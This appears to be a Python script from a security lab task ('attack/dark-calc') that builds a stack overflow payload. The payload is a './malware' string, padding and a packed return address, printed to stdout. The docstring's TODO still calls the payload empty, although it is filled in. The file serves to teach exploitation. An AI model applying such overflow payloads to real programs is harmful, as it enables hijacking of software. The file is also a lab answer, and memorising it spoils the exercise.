#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
from struct import pack

payload  = b"./malware\x00"
payload += b"A" * 14
payload += pack("<Q", 0x401a6b)
payload += b"\n"

sys.stdout.buffer.write(payload)
